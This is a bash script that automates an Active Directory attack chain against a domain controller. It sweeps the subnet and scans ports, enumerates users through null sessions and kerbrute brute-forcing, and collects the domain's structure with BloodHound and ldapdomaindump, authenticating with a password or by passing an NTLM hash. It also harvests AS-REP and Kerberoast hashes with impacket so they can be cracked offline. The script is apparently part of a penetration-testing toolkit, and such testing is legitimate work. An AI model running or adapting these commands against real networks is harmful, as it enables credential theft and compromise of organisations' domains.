#!/bin/bash
# ad_enum.sh — AD Enumeration: Host Discovery + Unauthenticated + Authenticated Enumeration
# Usage: ./ad_enum.sh <DC_IP> <DOMAIN> <OUT> [USERNAME] [PASSWORD_OR_HASH] [--phase=N]
#
# Phases:
#   1       Host discovery + service scan
#   2       Unauthenticated enumeration (null sessions, kerbrute user enum, LDAP anon)
#   2auth   Authenticated enumeration (requires USERNAME + PASSWORD/HASH)

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/common_ad.sh"

# --- Args ---
DC_IP="${1:?Usage: $0 <DC_IP> <DOMAIN> <OUT> [USERNAME] [PASSWORD_OR_HASH] [--phase=N]}"
DOMAIN="${2:?Usage: $0 <DC_IP> <DOMAIN> <OUT> [USERNAME] [PASSWORD_OR_HASH] [--phase=N]}"
OUT="${3:?Usage: $0 <DC_IP> <DOMAIN> <OUT> [USERNAME] [PASSWORD_OR_HASH] [--phase=N]}"
USERNAME="${4:-}"
CREDENTIAL="${5:-}"

NTLM_HASH=""
PASSWORD=""
if echo "$CREDENTIAL" | grep -q ':'; then
  NTLM_HASH="$CREDENTIAL"
else
  PASSWORD="$CREDENTIAL"
fi

PHASE="all"
for arg in "$@"; do
  case "$arg" in
    --phase=*) PHASE="${arg#--phase=}" ;;
  esac
done

mkdir -p "$OUT"/{enum,hashes,bloodhound}

check_dc_connectivity "$DC_IP" || exit 1

CME=$(find_cme)

# ============================================================
# PHASE 1 — Host Discovery & Service Scan
# ============================================================

if [[ "$PHASE" == "1" || "$PHASE" == "all" ]]; then
  if phase_done "1_portscan" "$OUT"; then
    ok "PHASE 1 already done — skipping ($(count_lines "$OUT/enum/live_hosts.txt") hosts)"
  else
    log "PHASE 1 — Host Discovery & Service Scan"

    if require_tool nmap; then
      log "nmap: DC service scan"
      nmap -sC -sV -Pn -T4 \
        -p 53,88,135,139,389,445,464,593,636,1433,3268,3269,3389,5985,5986,9389 \
        "$DC_IP" -oN "$OUT/enum/nmap_dc.txt" 2>/dev/null
      ok "nmap DC scan complete"

      SUBNET=$(echo "$DC_IP" | cut -d'.' -f1-3)
      log "nmap: ping sweep of $SUBNET.0/24"
      nmap -sn -T4 "$SUBNET.0/24" 2>/dev/null \
        | grep "report for" | awk '{print $NF}' \
        | tr -d '()' > "$OUT/enum/live_hosts.txt"
      HOSTS_COUNT=$(count_lines "$OUT/enum/live_hosts.txt")
      ok "Live hosts in /24: $HOSTS_COUNT"
    fi

    if has_tool rustscan; then
      log "rustscan: fast full port scan of DC"
      rustscan -a "$DC_IP" --ulimit 5000 -- -sV -Pn 2>/dev/null \
        | tee "$OUT/enum/rustscan_dc.txt" >/dev/null
      ok "rustscan complete"
    fi

    mark_done "1_portscan" "$OUT"
    log "PHASE 1 complete"
  fi
fi

# ============================================================
# PHASE 2 — Unauthenticated Enumeration
# ============================================================

if [[ "$PHASE" == "2" || "$PHASE" == "all" ]]; then
  if phase_done "2_unauth_enum" "$OUT"; then
    ok "PHASE 2 (unauth) already done — skipping ($(count_lines "$OUT/enum/users.txt") users)"
  else
    log "PHASE 2 — Unauthenticated Enumeration"

    # enum4linux-ng null session
    if has_tool enum4linux-ng; then
      log "enum4linux-ng: null session enumeration"
      enum4linux-ng -A -oJ "$OUT/enum/enum4linux" "$DC_IP" 2>/dev/null || true
      ok "enum4linux-ng complete"
    elif has_tool enum4linux; then
      log "enum4linux: null session enumeration"
      enum4linux -a -u "" -p "" "$DC_IP" > "$OUT/enum/enum4linux.txt" 2>/dev/null || true
      ok "enum4linux complete"
    else
      warn "enum4linux-ng and enum4linux not found — skipping"
    fi

    # rpcclient null session
    if has_tool rpcclient; then
      log "rpcclient: null session queries"
      {
        echo "=== enumdomusers ==="
        rpcclient -U "" -N "$DC_IP" -c "enumdomusers" 2>/dev/null | head -200
        echo "=== enumdomgroups ==="
        rpcclient -U "" -N "$DC_IP" -c "enumdomgroups" 2>/dev/null | head -50
        echo "=== querydominfo ==="
        rpcclient -U "" -N "$DC_IP" -c "querydominfo" 2>/dev/null
      } > "$OUT/enum/rpcclient_null.txt" 2>/dev/null || true
      grep -oP '\[.*?\]' "$OUT/enum/rpcclient_null.txt" 2>/dev/null \
        | grep -v '0x' | tr -d '[]' | sort -u >> "$OUT/enum/users_rpcclient.txt" || true
      ok "rpcclient null session complete"
    fi

    # smbclient null session
    if has_tool smbclient; then
      log "smbclient: null session share listing"
      smbclient -L "//$DC_IP" -N 2>/dev/null > "$OUT/enum/smb_shares_null.txt" || true
      ok "smbclient share listing complete"
    fi

    # LDAP anonymous bind
    if has_tool ldapsearch; then
      log "ldapsearch: anonymous bind"
      ldapsearch -x -H "ldap://$DC_IP" -b "" -s base namingContexts 2>/dev/null \
        > "$OUT/enum/ldap_anon.txt" || true
      ok "ldapsearch anonymous bind complete"
    fi

    # kerbrute user enumeration
    if has_tool kerbrute; then
      SECLISTS=$(find_seclists || true)
      USERLIST=""
      if [ -n "$SECLISTS" ]; then
        for f in \
          "$SECLISTS/Usernames/Names/names.txt" \
          "$SECLISTS/Usernames/top-usernames-shortlist.txt"; do
          [ -f "$f" ] && USERLIST="$f" && break
        done
      fi
      if [ -z "$USERLIST" ]; then
        for f in \
          "$(dirname "$OUT")/userlist.txt" \
          "$HOME/userlist.txt" \
          "/opt/userlist.txt"; do
          [ -f "$f" ] && USERLIST="$f" && break
        done
      fi

      if [ -n "$USERLIST" ]; then
        log "kerbrute: user enumeration against $DOMAIN"
        kerbrute userenum -d "$DOMAIN" --dc "$DC_IP" \
          "$USERLIST" -o "$OUT/enum/kerbrute_users.txt" 2>/dev/null || true
        grep "VALID USERNAME" "$OUT/enum/kerbrute_users.txt" 2>/dev/null \
          | awk '{print $NF}' | cut -d'@' -f1 >> "$OUT/enum/users.txt" || true
        ok "kerbrute user enum complete"
      else
        warn "No userlist found for kerbrute — provide userlist.txt in $HOME/ or $OUT/../"
      fi
    fi

    # Consolidate usernames
    cat "$OUT/enum/users_rpcclient.txt" "$OUT/enum/users.txt" 2>/dev/null \
      | sort -u -o "$OUT/enum/users.txt" || true
    USERS_COUNT=$(count_lines "$OUT/enum/users.txt")
    ok "Total users: $USERS_COUNT → $OUT/enum/users.txt"

    mark_done "2_unauth_enum" "$OUT"
    log "PHASE 2 complete"
  fi
fi

# ============================================================
# PHASE 2auth — Authenticated Enumeration
# ============================================================

if [[ "$PHASE" == "2auth" || "$PHASE" == "all" ]]; then
  if [ -z "$USERNAME" ]; then
    warn "PHASE 2auth requires USERNAME — skipping (rerun with credentials)"
  elif phase_done "2_auth_enum" "$OUT"; then
    ok "PHASE 2auth already done — skipping"
  else
    log "PHASE 2auth — Authenticated Enumeration as $USERNAME"

    # Validate credentials
    if [ -n "$CME" ]; then
      log "$CME: validating credentials"
      if [ -n "$NTLM_HASH" ]; then
        $CME smb "$DC_IP" -u "$USERNAME" -H "$NTLM_HASH" 2>/dev/null \
          | tee "$OUT/enum/cme_auth.txt" | grep -E "(\[+\]|\[-\])" || true
      else
        $CME smb "$DC_IP" -u "$USERNAME" -p "$PASSWORD" 2>/dev/null \
          | tee "$OUT/enum/cme_auth.txt" | grep -E "(\[+\]|\[-\])" || true
      fi
    fi

    # ldapdomaindump
    if has_tool ldapdomaindump; then
      log "ldapdomaindump: full LDAP data collection"
      mkdir -p "$OUT/enum/ldap"
      if [ -n "$NTLM_HASH" ]; then
        ldapdomaindump --no-json --no-grep \
          -u "$DOMAIN\\$USERNAME" --ntlm "$NTLM_HASH" \
          -o "$OUT/enum/ldap" "ldap://$DC_IP" 2>/dev/null || true
      else
        ldapdomaindump --no-json --no-grep \
          -u "$DOMAIN\\$USERNAME" -p "$PASSWORD" \
          -o "$OUT/enum/ldap" "ldap://$DC_IP" 2>/dev/null || true
      fi
      ok "ldapdomaindump complete → $OUT/enum/ldap/"
    fi

    # bloodhound-python
    if has_tool bloodhound-python; then
      log "bloodhound-python: collecting all AD objects"
      cd "$OUT/bloodhound" || { err "Cannot cd to bloodhound output dir"; exit 1; }
      if [ -n "$NTLM_HASH" ]; then
        bloodhound-python -d "$DOMAIN" -u "$USERNAME" \
          --hashes "$NTLM_HASH" -dc "$DC_IP" -c All --zip 2>/dev/null || true
      else
        bloodhound-python -d "$DOMAIN" -u "$USERNAME" \
          -p "$PASSWORD" -dc "$DC_IP" -c All --zip 2>/dev/null || true
      fi
      cd - >/dev/null 2>&1 || true
      ok "bloodhound-python complete → $OUT/bloodhound/"
    else
      warn "bloodhound-python not found — run SharpHound.exe on a Windows target instead"
    fi

    # AS-REP Roasting candidates (hash collection — cracking happens in ad-exploitation)
    if has_tool impacket-GetNPUsers; then
      log "impacket-GetNPUsers: identifying AS-REP roastable accounts"
      if [ -n "$NTLM_HASH" ]; then
        impacket-GetNPUsers "$DOMAIN/$USERNAME" -hashes "$NTLM_HASH" \
          -dc-ip "$DC_IP" -format hashcat \
          -outputfile "$OUT/hashes/asrep_hashes.txt" 2>/dev/null || true
      else
        impacket-GetNPUsers "$DOMAIN/$USERNAME:$PASSWORD" \
          -dc-ip "$DC_IP" -format hashcat \
          -outputfile "$OUT/hashes/asrep_hashes.txt" 2>/dev/null || true
      fi
      ok "AS-REP roastable hashes: $(count_lines "$OUT/hashes/asrep_hashes.txt")"
    fi

    # Kerberoastable SPN candidates
    if has_tool impacket-GetUserSPNs; then
      log "impacket-GetUserSPNs: identifying Kerberoastable SPNs"
      if [ -n "$NTLM_HASH" ]; then
        impacket-GetUserSPNs "$DOMAIN/$USERNAME" -hashes "$NTLM_HASH" \
          -dc-ip "$DC_IP" -outputfile "$OUT/hashes/kerberoast_hashes.txt" 2>/dev/null || true
      else
        impacket-GetUserSPNs "$DOMAIN/$USERNAME:$PASSWORD" \
          -dc-ip "$DC_IP" -outputfile "$OUT/hashes/kerberoast_hashes.txt" 2>/dev/null || true
      fi
      ok "Kerberoastable hashes: $(count_lines "$OUT/hashes/kerberoast_hashes.txt")"
    fi

    mark_done "2_auth_enum" "$OUT"
    log "PHASE 2auth complete"
  fi
fi

# ============================================================
# EMIT SUMMARY
# ============================================================

USERS=$(count_lines "$OUT/enum/users.txt")
HOSTS=$(count_lines "$OUT/enum/live_hosts.txt")
ASREP=$(count_lines "$OUT/hashes/asrep_hashes.txt")
KERB=$(count_lines "$OUT/hashes/kerberoast_hashes.txt")
BH_ZIP=$(ls "$OUT/bloodhound/"*.zip 2>/dev/null | wc -l | tr -d ' ')

emit_summary "{
  \"phase\": \"ad_recon\",
  \"dc_ip\": \"$DC_IP\",
  \"domain\": \"$DOMAIN\",
  \"users_found\": $USERS,
  \"live_hosts\": $HOSTS,
  \"asrep_hashes\": $ASREP,
  \"kerberoast_hashes\": $KERB,
  \"bloodhound_zips\": $BH_ZIP,
  \"output_dir\": \"$OUT\"
}"
